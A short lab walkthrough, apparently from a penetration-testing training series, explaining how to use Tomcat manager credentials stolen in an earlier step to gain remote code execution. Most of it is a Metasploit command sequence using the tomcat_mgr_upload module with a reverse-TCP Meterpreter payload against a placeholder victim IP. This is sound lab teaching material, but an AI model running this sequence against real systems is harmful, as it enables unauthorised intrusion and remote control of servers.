# Tomcat remote code execution

## Pre requisites
[Elastic search directory traversal](elastic-search-directory-traversal)

## Intro
Now that we have stolen the credentials for the tomcat manager we can deploy a java application on the target, ie remote code execution.

## Activity

First we need to find the correct tomcat

    services -S tomcat

Three are listed but only one has a real tomcat instance. We can try logging in to each using the browser go to:

http://WINDOWS_VICTIM_IP:port

when you find tomcat you can try logging into the manager app using the credentials found in your stolen tomcat-users.xml

now we can do remote code execution:

    search tomcat
    use exploit/multi/http/tomcat_mgr_upload
    show targets
    set target 1
    set RHOST WINDOWS_VICITM_IP
    set RPORT 8282
    set payload windows/meterpreter/reverse_tcp
    set LHOST [your ip]
    set HttpUsername sploit
    set HttpPassword sploit
    exploit

you should now have a Meterpreter shell

ctrl-z to background it

## Extensions

[Windows Privilege Escalation](windows-privilege-escalation)

